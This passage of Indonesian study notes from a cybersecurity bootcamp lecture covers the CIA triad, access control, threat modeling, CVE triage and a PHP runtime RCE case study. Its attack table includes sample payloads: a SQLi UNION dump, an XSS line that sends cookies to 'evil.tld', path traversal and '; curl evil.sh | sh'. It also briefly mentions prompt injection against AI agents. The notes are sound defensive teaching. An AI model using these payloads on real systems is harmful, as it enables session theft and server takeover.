# Pertemuan 01 — Cyber Security Fundamentals

> **Sumber:** `materi it learning 01.pptx.pdf` — IT Learning / Bootcamp Series, Introduction · Session 01 (16 slide)
> **Dicatat:** 12 Desember 2026 · progres belajar security, pertemuan 1
> **Cara baca:** tiap `##` = satu slide. Poin asli slide aku kutip dulu, habis itu ada **Penjelasan** (versi lebih dalam) dan **Contoh** (kasus konkret, banyak yang aku ambil dari stack yang aku udah kenal: Node/Express + PostgreSQL).

---

## Peta satu pertemuan

| # | Bagian | Isi singkat |
|---|--------|-------------|
| 01 | Orientation | Mindset sebelum nyentuh tools |
| 02 | The Basics | Definisi + 3 cabang security |
| 03 | Core Principle | CIA Triad |
| 04 | Security Controls | Authn vs authz, least privilege |
| 05 | Threat Model | 6 istilah yang wajib dibedakan |
| 06 | Attack Surface | Dari mana sistem bisa diserang |
| 07 | Common Attacks | 6 pola serangan |
| 08 | Vulnerability Intelligence | CVE ≠ CVSS ≠ CWE |
| 09 | CVE Workflow | Baca advisory dalam 60 detik |
| 10 | Current Issue | Studi kasus PHP2Shell |
| 11 | Threat Landscape 2026 | 4 tren |
| 12 | Practitioner Mindset | Temuan → tindakan |
| 13 | Ethics & Legality | Batas boleh dan tidak |
| 14 | Mini Challenge | Latihan reasoning |
| 15 | Closing | 5 hal yang wajib diingat |
| 16 | Resources | Sumber primer + tugas |

Alurnya sengaja: **konsep dulu, tools nanti**. Kalau langsung ke Burp/Nmap tanpa paham CIA, threat model, dan istilah vulnerability, hasilnya cuma "scan, panik, patch random".

---

## 01 / Orientation — mindset

> **Pondasi berpikir sebelum masuk ke tools dan praktik.**
> **MINDSET: pahami risiko → validasi bukti → mitigasi → evaluasi**
> Bukan sekadar "bisa hacking", tetapi mampu menjaga sistem tetap aman.
> Tiga pilar bahasan: **Fundamental · Threat Landscape · Real-World Case**.

### Penjelasan

Ini satu-satunya slide yang isinya bukan fakta, tapi *cara kerja otak* saat ngurus security. Empat langkahnya bukan slogan — masing-masing harus ninggalin artefak yang bisa dicek orang lain:

| Langkah | Pertanyaan inti | Artefak yang dihasilkan |
|---|---|---|
| **Pahami risiko** | Apa yang bisa hilang, seberapa gampang, sebesar apa? | risk register / prioritas |
| **Validasi bukti** | Beneran bisa dieksploitasi di *setup kita*, atau cuma teori dari scanner? | PoC / log / screenshot / versi & konfigurasi |
| **Mitigasi** | Apa kontrol paling murah & efektif? | patch, config, kode, proses |
| **Evaluasi** | Setelah ditambal, masih bisa? ketahuan kalau ada yang nyoba lagi? | test ulang + monitoring |

Kenapa urutannya penting: **tools menghasilkan klaim, bukan kebenaran.** Scanner bilang "CRITICAL, CVSS 9.8" itu input, bukan keputusan. Keputusan butuh konteks: apakah kode yang rentan itu jalan di aplikasi kita? Terpapar internet? Ada yang udah ngeksploitasi? Apa dampaknya ke bisnis?

Kalimat "bukan sekadar bisa hacking": penyerang cuma butuh **satu lubang** yang lolos, defender harus nutup semua lubang **dan** bisa mendeteksi yang lolos. Skill defensive (desain, hardening, detection, respons) jauh lebih banyak jamnya daripada skill offensive.

### Contoh

Kamu jalankan `npm audit` di proyek Express, keluar 1 advisory **CRITICAL** di package transitive yang kamu nggak pernah `import` langsung.

- ❌ Reaksi tools-first: `npm audit fix --force`, semua dependency naik major, build pecah, production down.
- ✅ Reaksi mindset slide ini: cek (1) package-nya kepakai nggak di dependency tree runtime, (2) fungsi rentannya kepanggil nggak dari kode kita, (3) advisory bilang butuh kondisi apa, (4) ada PoC publik / masuk KEV nggak, (5) kalau nggak reachable → catat sebagai risiko rendah + jadwalkan upgrade; kalau reachable → patch sekarang, test, lalu pantau log.

---

## 02 / The Basics — Cyber Security itu apa?

> **Melindungi sistem, jaringan, aplikasi, dan data dari penyalahgunaan.**
>
> - **OFFENSIVE SECURITY** — Pentest · Red Team. *Mencari kelemahan secara terotorisasi.*
> - **DEFENSIVE SECURITY** — SOC · Detection · IR. *Mendeteksi, merespons, dan memulihkan.*
> - **APPSEC & FORENSICS** — Secure coding · DFIR. *Mencegah bug dan menyelidiki insiden.*
>
> **Security = PEOPLE + PROCESS + TECHNOLOGY**

### Penjelasan

Tiga kolom itu **fungsi/peran, bukan dunia terpisah** — di tim kecil satu orang bisa merangkap ketiganya. Bedanya cuma *arah kerja*:

- **Offensive** = "gimana caranya nembus?" Kerjanya *sebelum* insiden, dengan izin. Output: temuan + bukti + rekomendasi.
- **Defensive** = "gimana caranya tahu ada yang nembus, dan cepet pulihin?" Kerjanya 24/7, berhadapan sama alert dan log.
- **AppSec & Forensics** = dua ujung: *sebelum* (nulis kode yang nggak gampang dibobol) dan *sesudah* (bedah bukti: dari mana masuk, apa yang diambil, sampai mana nyebar).

Dan yang paling sering dilupakan: **PEOPLE + PROCESS + TECHNOLOGY**. Teknologi tanpa proses = WAF yang alert-nya nggak ada yang baca. Proses tanpa teknologi = SOP password kuat tapi nggak ada MFA dan nggak ada yang enforce. People = yang paling gampang dieksploitasi (phishing) dan paling sering jadi akar insiden (salah config, `git push` berisi `.env`).

### Contoh

Satu bug yang sama, tiga peran, tiga output berbeda. Bug: `GET /api/dokumen/:id` nggak ngecek pemilik dokumen.

| Peran | Apa yang dikerjakan | Output |
|---|---|---|
| Offensive (pentest) | Bikin 2 akun, enumerasi id, buktiin dokumen akun A kebaca akun B | laporan + request/response sebagai bukti |
| AppSec | Tambah object-level check di handler + negative test di CI | PR + test `403` untuk bukan pemilik |
| Defensive | Tambah alert: satu user akses >N dokumen berbeda dalam 1 menit | detection rule + dashboard |

Kalau cuma satu peran yang jalan, lubangnya tetap ada di salah satu sisi.

---

## 03 / Core Principle — CIA Triad

> **Tiga tujuan utama keamanan informasi.**
>
> - **C — Confidentiality:** hanya pihak berwenang yang dapat mengakses data. *Contoh slide: data paspor bocor.*
> - **I — Integrity:** data tetap akurat dan tidak diubah tanpa izin. *Contoh slide: nominal transaksi diubah.*
> - **A — Availability:** sistem tersedia saat dibutuhkan. *Contoh slide: layanan lumpuh karena DDoS.*

### Penjelasan

CIA itu **tiga sumbu trade-off**, bukan checklist yang harus 100% di semua sumbu. Nambah satu sumbu biasanya ngurangin sumbu lain: enkripsi kuat (C) bikin query lebih lambat (A); audit log super detail (I/accountability) makan storage (A); sistem dikunci total (C) bikin user nggak bisa kerja (A). Kerja security = milih titik seimbang sesuai nilai asetnya.

Detail yang sering disalahpahami:

- **Confidentiality** bukan cuma "ada password". Ini soal *siapa boleh lihat apa*: data at-rest (disk, backup), in-transit (TLS), dan in-use (siapa di DB yang bisa `SELECT`). Bocor lewat hal sepele: endpoint IDOR, S3 bucket public, log yang ngelog body request berisi NIK, screenshot di grup WA.
- **Integrity** = data nggak berubah tanpa izin **dan** bisa dibuktikan nggak berubah (hash/HMAC, signature, audit trail). Termasuk *authenticity*: yakin data ini dari sumber yang benar.
- **Availability** bukan cuma "server hidup". Termasuk performa, kapasitas, dan **pemulihan** — ransomware yang mengenkripsi semua data itu serangan Availability, dan backup yang nggak pernah dites restore itu Availability palsu.

### Contoh

| Skenario | Sumbu | Kenapa |
|---|---|---|
| `GET /api/dokumen/1042` balikin scan KTP milik user lain | **C** | akses data tanpa otorisasi |
| Body request `{ "nominal": 5000 }` diubah jadi `5000000` dan lolos karena handler nyemplak `req.body` ke `UPDATE` | **I** | data diubah tanpa izin (mass assignment/parameter tampering) |
| Tabel `users` di-`DROP` lewat SQLi, atau ransomware mengenkripsi data | **A** (+I) | layanan/data nggak bisa dipakai |
| Attacker nimpa file log audit biar jejak hilang | **I** (+accountability) | bukti bisa dimanipulasi |
| DDoS ke endpoint login → semua user nggak bisa masuk | **A** | layanan nggak tersedia |

Satu insiden biasanya kena lebih dari satu sumbu. Data breach = C bocor, tapi sering juga A (sistem dimatikan buat investigasi) dan I (attacker sempat modifikasi data).

---

## 04 / Security Controls — login ≠ punya semua akses

> **Authentication menjawab "siapa kamu?" — Authorization menjawab "boleh apa?".**
>
> - **AUTHENTICATION:** Password · MFA · Passkey
> - **AUTHORIZATION:** Role · Permission · Policy
> - **ACCOUNTABILITY:** Audit log · Monitoring
>
> **Prinsip kunci: Least Privilege · Defense in Depth · Zero Trust**

### Penjelasan

Ini slide paling "kena" buat developer. Tiga pertanyaan yang harus selalu dipisah di kode:

1. **Authn — siapa kamu?** Dicek sekali di awal (login / verifikasi token). Faktor: *something you know* (password), *something you have* (OTP, passkey/security key), *something you are* (biometrik). MFA = minimal dua faktor **beda jenis**; dua password bukan MFA.
2. **Authz — kamu boleh ngapain?** Dicek **di setiap request dan setiap objek**, bukan cuma "sudah login". Model: **RBAC** (role: admin/user), **ABAC** (atribut: departemen, jam akses), **ReBAC/policy** (relasi: pemilik dokumen ini).
3. **Accountability — siapa ngapain kapan?** Audit log yang nggak bisa dihapus user, ada `request_id`, user id, aksi, objek, hasil (allow/deny), IP. Tanpa ini, insiden nggak bisa direkonstruksi.

Tiga prinsip:

- **Least Privilege** — kasih akses minimum yang cukup buat kerja. User DB aplikasi jangan `SUPERUSER`, cukup `SELECT/INSERT/UPDATE` di tabel yang perlu. Token JWT jangan bawa `role: admin` buat semua orang.
- **Defense in Depth** — jangan andelin satu lapisan. Validasi input + parameterized query + permission DB + WAF: satu lapis jebol, masih ada yang lain.
- **Zero Trust** — "di dalam jaringan" ≠ "percaya". Setiap request diverifikasi ulang, termasuk service-to-service. VPN bukan pengganti authz.

### Contoh — bug klasik di Express

```js
// ❌ Authn ada, authz nggak ada
app.get('/api/dokumen/:id', verifyJwt, async (req, res) => {
  const doc = await db.query('SELECT * FROM dokumen WHERE id = $1', [req.params.id]);
  res.json(doc.rows[0]);          // siapa pun yang login bisa baca semua dokumen
});

// ✅ cek kepemilikan objek — otorisasi di level objek
app.get('/api/dokumen/:id', verifyJwt, async (req, res) => {
  const { rows } = await db.query(
    'SELECT * FROM dokumen WHERE id = $1 AND owner_id = $2',
    [req.params.id, req.user.sub]
  );
  if (!rows.length) return res.status(404).end(); // 404, bukan 403 — jangan bocorin keberadaan objek
  res.json(rows[0]);
});
```

Pertanyaan uji yang bagus: *"Kalau aku ganti id di URL jadi punya orang lain, apa yang terjadi?"* Kalau jawabannya "keluar datanya", itu bukan bug autentikasi — itu **authz** yang bolong, dan itu kategori bug paling sering di bug bounty (lihat IDOR/BOLA di bagian 07).

---

## 05 / Threat Model — bedakan 6 istilah ini

> **Gunakan istilah yang tepat saat membaca laporan security.**
>
> | Istilah | Arti |
> |---|---|
> | **ASSET** | yang perlu dilindungi |
> | **THREAT** | potensi penyebab kerugian |
> | **VULNERABILITY** | kelemahan sistem |
> | **EXPLOIT** | cara memanfaatkan kelemahan |
> | **ATTACK** | upaya serangan nyata |
> | **RISK** | kemungkinan × dampak |
>
> *"Tidak semua kelemahan punya CVE. Tidak semua CVE mudah dieksploitasi."*

### Penjelasan

Enam kata ini sering ketuker di laporan, dan begitu ketuker, prioritasnya jadi salah. Cara paling gampang: susun jadi satu rantai.

```
ASSET  ←diancam oleh—  THREAT  ←memanfaatkan—  VULNERABILITY  ←dipakai lewat—  EXPLOIT  →  jadi  ATTACK  →  menghasilkan  RISK
```

- **Asset**: yang punya nilai. Bisa data (KTP, hash password, kunci API), sistem (server, DB), reputasi, uang, atau *availability* itu sendiri.
- **Threat**: aktor/niat/kapabilitas. Bukan bug — ini "siapa yang mau nyakitin". Ada script kiddie, kriminal terorganisir (ransomware-as-a-service), insider (paling mahal), dan nation-state.
- **Vulnerability**: kelemahan konkret. Bisa di kode (missing authz), config (S3 public, `debug=true`), proses (nggak ada review), atau manusia (gampang di-phishing).
- **Exploit**: teknik/kode yang memanfaatkan vulnerability. Ada yang cuma PoC teori, ada yang weaponized tinggal `python exploit.py`.
- **Attack**: kejadian nyata — exploit dijalankan terhadap target.
- **Risk**: `kemungkinan × dampak`. Ini angka yang dipakai buat prioritas, bukan CVSS mentah.

Dua catatan dari slide yang penting banget:

1. **Tidak semua kelemahan punya CVE.** CVE itu untuk produk/publik yang terdaftar. Bug logika di aplikasi kamu (IDOR, business logic, race condition di checkout) biasanya **nggak punya CVE** — justru di situ bug bounty jalan.
2. **Tidak semua CVE mudah dieksploitasi.** Banyak yang butuh akses fisik, konfigurasi khusus, atau user interaction. Makanya "CVSS 9.8" ≠ "kita pasti kena".

### Contoh — satu skenario, enam istilah

Endpoint `GET /api/dokumen/:id` di aplikasi absensi.

| Istilah | Isi konkret |
|---|---|
| **Asset** | scan KTP + dokumen pribadi 500 mahasiswa di tabel `dokumen` |
| **Threat** | siapa pun yang punya akun (mahasiswa iseng), atau orang luar yang beli akun murah |
| **Vulnerability** | handler nggak ngecek `owner_id`; id-nya integer berurutan |
| **Exploit** | `curl -H "Authorization: Bearer ***" .../api/dokumen/1043` |
| **Attack** | loop id 1–500, simpan semua respons (enumerasi) |
| **Risk** | tinggi: dampak = kebocoran data pribadi (UU PDP), kemungkinan = tinggi karena cuma butuh akun + browser |

Perhatikan: yang bikin risk-nya tinggi bukan "severity" abstrak, tapi **kemudahan × jumlah data × kewajiban hukum**.

---

## 06 / Attack Surface — di mana sistem bisa diserang?

> **Attack surface = titik yang mungkin terekspos. Attack vector = jalur serangan.**
>
> - **WEB & API:** login · endpoint · upload
> - **IDENTITY:** email · MFA · akun admin
> - **INFRA:** port · VPN · cloud
> - **SUPPLY CHAIN:** library · package · CI/CD
>
> *Semakin luas attack surface, semakin penting inventarisasi dan hardening.*

### Penjelasan

**Surface** = semua "pintu dan jendela" yang bisa disentuh dari luar (dan dari dalam). **Vector** = jalur yang dipakai buat masuk lewat pintu itu. Contoh: surface = endpoint upload; vector = upload file `.php`/`.svg` berisi script, atau path traversal `../../`.

Surface itu bukan cuma yang sengaja kamu bikin. Yang sering kelewat:

- **Subdomain & environment lupa**: `staging.`, `dev.`, `old.`, `api-v1.` — sering tanpa auth atau versi lama yang masih rentan.
- **File & metadata**: `.git/` ke-upload, `/swagger`, `/api-docs`, source map, error stack trace yang nampilin path & versi.
- **Cloud**: bucket public, security group `0.0.0.0/0` di port 5432/6379, IAM key nyangkut di repo.
- **Supply chain**: dependency transitive, `postinstall` script, image Docker yang nggak di-pin, secret di CI (`CI_JOB_TOKEN`, `GITHUB_TOKEN`), artifact yang bisa ditimpa.
- **Manusia**: email support (phishing), helpdesk (social engineering reset password), laptop dev.

**Hardening** bukan cuma "lindungi yang ada", tapi **kurangi jumlahnya**: hapus endpoint yang nggak dipakai, tutup port yang nggak perlu, matikan modul/default account, minimalkan dependency, pisahkan network. Surface kecil = lebih gampang diinventaris dan diuji.

### Contoh — inventaris surface proyek Express kecil

```
web            /login /register /api/dokumen /api/upload /api/admin
               /api/docs (swagger, tanpa auth)  ← surface
identity       reset password via email, JWT 7 hari, nggak ada MFA, 1 akun admin
infra          app:3000, postgres:5432 kebuka di 0.0.0.0, /var/backups/*.sql
supply chain   43 dependency npm, 12 outdated, 1 punya advisory, CI pakai secret repo
```

Dari daftar ini kelihatan: prioritas #1 bukan "beli WAF", tapi **tutup 5432**, **auth di /api/docs**, **cek dependency yang ada advisory**. Inventaris dulu, baru hardening.

---

## 07 / Common Attacks — kenali polanya

> **Fokus pada mekanisme, dampak, dan kontrol pencegahan.**
>
> | Serangan | Mekanisme | Kontrol |
> |---|---|---|
> | **PHISHING** | manipulasi pengguna | edukasi, MFA, filter email |
> | **SQLi** | input memengaruhi query | parameterized query |
> | **XSS** | script berjalan di browser | escaping, CSP |
> | **IDOR / BOLA** | akses objek tanpa izin | object-level authz |
> | **RCE** | kode berjalan di server | patch, sandbox, validasi |
> | **RANSOMWARE** | enkripsi / pencurian data | backup offline, segmentasi |
>
> *"Kontrol berbeda untuk tiap kelas masalah — tidak ada satu solusi untuk semua."*

### Penjelasan per serangan

**1. Phishing** — bukan serangan teknis, tapi manipulasi. Bentuk modern: domain mirip (`facbook.com`), halaman login tiruan yang *memang* meneruskan login ke situs asli (adversary-in-the-middle, jadi MFA/OTP ikut kecuri), "MFA fatigue" (spam push sampai korban Approve), dan spear-phishing yang nyebut nama atasanmu. Kontrol: passkey/FIDO2 (tahan phishing karena terikat domain), filter email, verifikasi lewat channel lain, budaya "kalau urgent minta password, itu red flag".

**2. SQL Injection** — input user masuk ke query sebagai *kode*, bukan *data*. Contoh klasik login: username `admin' --` bikin sisa query jadi komentar. Dampak: baca seluruh DB, ubah data, kadang `COPY ... TO PROGRAM` → RCE. Kontrol: **parameterized query / prepared statement** (`$1` di `pg`), bukan string concat; ORM juga harus dipakai benar; least privilege user DB.

**3. XSS** — script penyerang jalan di browser korban, jadi punya akses ke session/DOM halaman. Tiga jenis: *stored* (payload disimpan di DB, kena semua yang buka halaman), *reflected* (dari URL), *DOM-based* (dari `innerHTML`/`eval`). Dampak: curi token, aksi atas nama korban, keylogging form. Kontrol: output encoding sesuai konteks (HTML/JS/URL), hindari `innerHTML`, `HttpOnly`+`Secure` cookie, **CSP**.

**4. IDOR / BOLA** — Insecure Direct Object Reference / Broken Object Level Authorization (OWASP API #1). Hampir sama dengan contoh di bagian 04: kamu punya *akses sah* ke endpoint, tapi nggak ada cek "objek ini punya siapa". Ini bug #1 di API modern karena framework ngasih autentikasi gratis, otorisasi nggak. Kontrol: cek kepemilikan di query (`AND owner_id = ...`), deny by default, id non-sekuensial (UUID) cuma mitigasi tambahan — **bukan** fix.

**5. RCE** — *Remote Code Execution*: penyerang bisa menjalankan perintah/kode di server. Sumber umum: `eval`, deserialisasi objek dari input, command injection (`;`, `|`, `$()` di shell), upload file executable, dan bug memory-safety di runtime (lihat PHP2Shell di bagian 10). Dampak: paling fatal — baca file (`.env`, kunci DB), pivot ke internal, persistence, tambang crypto. Kontrol: hindari `exec` dengan string, pakai API tanpa shell, sandbox, patch runtime.

**6. Ransomware** — bukan cuma enkripsi; model sekarang **double extortion**: data dicuri dulu, baru dienkripsi, lalu diminta tebusan dua kali (buat dekripsi + biar nggak dipublikasi). Jalur masuk: VPN/RDP tanpa MFA, phishing, vulnerability yang belum dipatch, akun service. Kontrol: backup **offline/immutable** yang dites restore, segmentasi network, MFA di akses remote, detection untuk enkripsi massal, incident response plan.

### Contoh — pola serangan di aplikasi kita

| Serangan | Contoh konkret | Efek nyata |
|---|---|---|
| Phishing | Email "reset password SIMDA" → link ke `simda-login.xyz` | kredensial admin curi, MFA di-relay |
| SQLi | `GET /api/cari?q=' UNION SELECT email,password_hash FROM users--` | dump tabel user |
| XSS | Komentar `<img src=x onerror="fetch('//evil.tld?c='+document.cookie)">` | sesi admin diambil |
| IDOR | `/api/dokumen/1043` padahal kamu user 7 | data pribadi orang lain |
| RCE | `?file=../../../../etc/passwd` atau `; curl evil.sh \| sh` | server dikuasai |
| Ransomware | RDP admin password lemah → deploy encryptor | operasional mati, data dijual |

Satu poin slide yang layak dihafal: **nggak ada satu kontrol yang nutup semua**. WAF bisa blokir sebagian SQLi, tapi nggak nolongin IDOR. CSP nggak nolongin RCE. Tiap kelas masalah punya kontrol di lapisan yang beda — itu sebabnya "Defense in Depth".

---

## 08 / Vulnerability Intelligence — CVE ≠ CVSS ≠ CWE

> **Tiga istilah yang wajib dibedakan.**
>
> - **CVE** — ID unik untuk kerentanan yang dipublikasikan.
> - **CVSS** — skor / severity teknis kerentanan.
> - **CWE** — kategori jenis kelemahan software.
>
> **Prioritas = severity + eksposur + bukti eksploitasi + dampak bisnis**

### Penjelasan

| Istilah | Menjawab | Format | Siapa yang urus |
|---|---|---|---|
| **CVE** | "kerentanan yang mana?" | `CVE-2026-109618` | MITRE + CNA (mis. PHP project), record di `cve.org` |
| **CVSS** | "seberapa parah secara teknis?" | `9.2` + vector `CVSS:4.0/AV:N/...` | FIRST (spec), NVD/CNA yang ngasih skor |
| **CWE** | "ini jenis kelemahan apa?" | `CWE-416` use-after-free | MITRE |

**CVE** itu **identifier, bukan penilaian**. Satu CVE = satu kerentanan spesifik di satu produk/versi. Punya CVE artinya sudah dipublikasi & punya jalur koordinasi, bukan berarti "sudah ada exploit".

**CVSS** itu skor 0–10 dari metrik teknis: `AV` (jalur: Network/Adjacent/Local/Physical), `AC` (kompleksitas), `PR` (butuh privilege?), `UI` (butuh user interaction?), dan dampak ke `C/I/A`. Ada *base* (sifat bug), *temporal* (ada exploit? ada fix?), *environmental* (kondisi kita). Poin penting: CVSS **nggak tahu** apakah komponen rentannya ada di sistemmu, atau apakah endpoint-nya internet-facing. Jadi CVSS itu *severity*, bukan *risk* kamu.

**CWE** itu **taksonomi**, dipakai buat pola dan akar masalah (dan buat belajar: satu CWE = satu kelas bug dengan pola fix yang mirip). Contoh: `CWE-79` XSS, `CWE-89` SQLi, `CWE-639` authorization bypass via user-controlled key (IDOR), `CWE-416` use-after-free, `CWE-434` unrestricted upload.

Dua sumber tambahan yang bikin prioritas jauh lebih akurat:

- **CISA KEV** — katalog kerentanan yang **terbukti dieksploitasi di dunia nyata**. Kalau ada di KEV, bobotnya naik drastis dibanding CVSS-nya.
- **EPSS** — estimasi probabilitas dieksploitasi dalam 30 hari ke depan (0–1). Bagus buat "dari 200 CVE, mana yang paling mungkin dipakai".

### Contoh — PHP2Shell dipetakan ke tiga istilah

| Istilah | Nilai |
|---|---|
| CVE | `CVE-2026-109618` (RCE via OOM corruption) + `CVE-2026-109619` (stale global state / use-after-free) |
| CVSS | 9.2 (CVSS v4.0, dari PHP security team) — **catatan:** ID CVE yang beredar sebelum rilis sempat bawa skor 10.0 yang salah |
| CWE | `CWE-416` use-after-free (+ CWE-755, CWE-824, CWE-1325 menurut klasifikasi NVD) |

Contoh kenapa prioritas ≠ CVSS: ada CVE skor **5.3** yang cuma bisa dipakai buat *bypass login* di endpoint publik — buat kamu itu lebih urgent daripada CVE **9.8** di library yang nggak pernah dieksekusi di runtime. Prioritas = severity **+ eksposur + bukti eksploitasi + dampak bisnis**.

---

## 09 / CVE Workflow — cara membaca advisory dalam 60 detik

> **Jangan mulai dari exploit — mulai dari bukti dan konteks.**
>
> 1. **PRODUCT / VERSION** → 2. **PREREQUISITES** → 3. **IMPACT** → 4. **EXPLOIT STATUS** → 5. **PATCH / MITIGATION**
>
> Sumber: **NVD · Vendor advisory · CISA KEV · MITRE CWE**

### Penjelasan

Urutan ini dirancang supaya kamu bisa **mengeliminasi cepat**. Tiap langkah punya pertanyaan "kalau jawabannya bukan X, stop di sini".

1. **Product/version** — "kita pakai produk ini? versinya masuk range yang kena?" Kalau nggak, selesai (tapi catat buat inventory).
2. **Prerequisites** — kondisi yang harus ada supaya bug-nya hidup: butuh login? konfigurasi non-default? modul tertentu aktif? Windows-only? Ini langkah yang paling sering nge-filter false alarm.
3. **Impact** — apa yang bisa dilakukan penyerang: baca data, ubah, eksekusi kode, DoS, privilege escalation. Petakan ke CIA.
4. **Exploit status** — PoC publik? weaponized? masuk KEV? dieksploitasi in-the-wild? Ini yang nentuin "burning" atau "jadwalin minggu depan".
5. **Patch/mitigation** — versi fix, atau workaround kalau belum bisa upgrade (matikan modul, blokir rule, restrict akses).

Baca sumbernya berurutan: **vendor advisory dulu** (paling akurat & ada detail teknis + versi fix), lalu **NVD** (skor & CWE), lalu **KEV** (status eksploitasi), lalu **CWE** kalau mau paham kelas bug-nya.

### Contoh — 60 detik baca advisory PHP2Shell

| Langkah | Yang kamu temukan | Keputusan |
|---|---|---|
| 1. Product/version | PHP 8.2.x < 8.2.35, 8.3.x < 8.3.36, 8.4.x < 8.4.27, 8.5.x < 8.5.12. Semua SAPI: FPM, mod_php, php-cgi, FrankenPHP, LiteSpeed | Stack kita pakai PHP? cek `php -v` / image Docker |
| 2. Prerequisites | **unauthenticated**, cukup kirim request; risiko tertinggi di mod_php (sebelum kode aplikasi jalan) | nggak ada "butuh admin" → exposure besar |
| 3. Impact | RCE (C/I/A semua kena) + potensi memory disclosure | setara "server dikuasai" |
| 4. Exploit status | ada percobaan exploit 17 Okt (4 hari sebelum disclosure), exploit publik beredar, **masuk CISA KEV 26 Okt** | bukan teori → urgent |
| 5. Patch | upgrade ke versi fix, restart service; EOL 7.4–8.1 cuma dapat backport | patch + verifikasi + cek log |

Total: 5 baris, nggak perlu baca exploit write-up dulu. Baru setelah ini, kalau mau bikin detection, baca detail teknisnya.

---

## 10 / Current Issue — PHP2Shell: mengapa RCE serius?

> **Studi kasus untuk memahami hubungan kerentanan → exploitability → impact.**
>
> - **POTENTIAL IMPACT:** akses data · perubahan file · gangguan layanan
> - **REALITY CHECK:** *RCE ≠ otomatis root/admin penuh*
> - **PHP RUNTIME:** bug di runtime PHP sendiri, bukan di kode aplikasi
> - **MEMORY SAFETY:** use-after-free / kondisi memori
> - **RESPONSIBLE RESPONSE:** cek versi & advisory resmi → patch → verifikasi → tinjau log

### Fakta yang udah dicek (Oktober 2026)

| Item | Isi |
|---|---|
| CVE | `CVE-2026-109618` (OOM corruption) & `CVE-2026-109619` (stale global state / use-after-free) |
| Skor | CVSS v4.0 **9.2** dari PHP security team (bukan 10.0 — itu skor salah yang beredar sebelum rilis) |
| Jenis | unauthenticated **RCE** di PHP core; `CWE-416` (dan CWE-755/824/1325 per NVD) |
| Terdampak | semua instalasi PHP yang melayani request web: PHP-FPM, Apache `mod_php`, `php-cgi`, FrankenPHP, LiteSpeed. Risiko tertinggi `mod_php` karena exploit jalan **sebelum** kode aplikasi dieksekusi |
| Versi kena / fix | 8.2.x < **8.2.35** · 8.3.x < **8.3.36** · 8.4.x < **8.4.27** · 8.5.x < **8.5.12**. 7.4–8.1 cuma backport source; 5.4–7.3 EOL tanpa fix |
| Status | exploit dicoba di dunia nyata **17 Okt** (4 hari sebelum disclosure), exploit publik beredar, masuk **CISA KEV 26 Okt 2026** |

Sumber: PHP security release (21 Okt 2026), CISA alert 21 Okt + update KEV 26 Okt, FAQ Tenable, advisory Datadog/JFrog.

### Penjelasan — kenapa bug ini ada

PHP itu **persistent worker**: satu proses PHP-FPM/mod_php melayani banyak request bergantian. Antar request, sebagian state harus di-reset. Dua bug ini lahir dari reset yang nggak bersih:

- **CVE-2026-109618** — PHP pakai `longjmp()` buat keluar dari *out-of-memory*. Kalau OOM kejadian saat data request baru sebagian ter-inisialisasi, cleanup berikutnya bisa memperlakukan data sampah sebagai data valid → penyerang bisa "menitipkan" isi memori lewat request yang gagal OOM.
- **CVE-2026-109619** — *use-after-free*: state dari request sebelumnya masih nunjuk ke memori yang sudah dibebaskan, lalu request berikutnya di worker yang sama memakainya. Efeknya bukan cuma RCE, tapi juga **memory disclosure** (bocor isi memori proses — bisa berisi data request user lain).

Ini kelas **memory safety** — sama keluarga dengan bug di C/C++/kernel. Bukan "kode aplikasi kamu salah nulis", tapi "runtime-nya salah ngurus memori". Efeknya: nggak ada input validation di aplikasi yang bisa nutup ini. Satu-satunya fix = **patch runtime**.

### Kenapa RCE dianggap paling serius

RCE = penyerang dapat menjalankan **perintah** di server, bukan cuma baca data. Begitu itu terjadi, batas "aplikasi" hilang:

1. **Baca file sensitif** — `.env`, `wp-config.php`, kunci SSH, kredensial DB, sertifikat.
2. **Akses DB langsung** — pakai kredensial dari config, bukan lewat aplikasi; bisa dump semua data.
3. **Pivot** — dari server web ke jaringan internal (DB, Redis, metadata cloud `169.254.169.254`).
4. **Persistence** — cron, webshell, systemd service, user baru.
5. **Merusak (A)** — enkripsi data, hapus backup, DoS.
6. **Amplifikasi** — server dipakai buat serangan lain / mining.

### Reality check: RCE ≠ otomatis root

Ini poin penting slide yang bikin kita nggak panik berlebihan: kode yang jalan biasanya adalah **user web server** (`www-data`, `apache`, `nginx`) — privilege terbatas. Tapi di banyak setup nyata itu nggak nolongin:

- Container/Docker sering jalan sebagai **root** di dalam container (default image lama), jadi RCE = root di container.
- Kredensial (`DB_PASSWORD`, API key, AWS key) biasanya ada **di file yang bisa dibaca user web** — jadi RCE tanpa root tetap bisa ambil semua data.
- Escalation lokal (`sudo` salah config, kernel bug, misi misconfig) sering jadi langkah berikutnya, dan PHP2Shell pernah dilaporkan dirantai dengan bug kernel (Fragnesia, `CVE-2026-46300`) buat dapat root di firewall.

Jadi kalimat "nggak otomatis root" bukan alasan santai — itu cuma cara benar menilai dampak.

### Responsible response — urutan yang benar

1. **Cek versi** — `php -v`, atau image Docker (`php:8.3-fpm-alpine`), termasuk aplikasi PHP "titipan" (WordPress, panel lama, phpMyAdmin).
2. **Baca advisory vendor** — versi fix, SAPI yang kena, workaround.
3. **Patch** — upgrade ke versi fix, **restart** service (patch tanpa restart = masih jalan kode lama).
4. **Verifikasi** — `php -v` di runtime yang beneran melayani traffic, bukan di laptop; kalau pakai container, pastikan image baru yang ke-deploy (bukan cuma `docker pull`).
5. **Tinjau log** — cari request aneh sebelum patch: POST ke path random, crash/OOM berulang, request dengan body aneh, proses `sh`/`curl`/`wget` yang lahir dari user web.
6. **Kalau ada indikasi kompromi → incident response**, bukan cuma patch. Rotasi kredensial, isolasi host, forensik, rebuild dari image bersih. Patch di sistem yang sudah dibobol nggak ngusir penyerang.

---

## 11 / Threat Landscape 2026 — empat tren

> **Teknologi baru memperluas peluang sekaligus risiko.**
>
> - **AI-ASSISTED ATTACKS** — phishing, automation, agent permissions
> - **SUPPLY CHAIN** — dependency, package, CI/CD secrets
> - **DATA BREACH** — credential theft, API, misconfiguration
> - **RANSOMWARE** — encryption + data extortion
>
> *"Tren berubah cepat — bedakan advisory resmi, laporan, dan klaim yang belum diverifikasi."*

### Penjelasan

**1. AI-assisted attacks.** Yang berubah bukan "AI bisa hack sendiri", tapi **biaya dan kecepatan**: phishing tanpa typo & bahasa natural per target, voice cloning buat vishing, otomatisasi recon, dan yang paling nyata di 2026 — **agent/AI assistant yang dikasih permission terlalu lebar** (token repo, akses email, browser session). Kalau agent bisa baca semua email + push ke repo, prompt injection di satu halaman web = jalur serangan. Kontrolnya klasik: least privilege buat agent, scope token, approval manusia buat aksi destruktif.

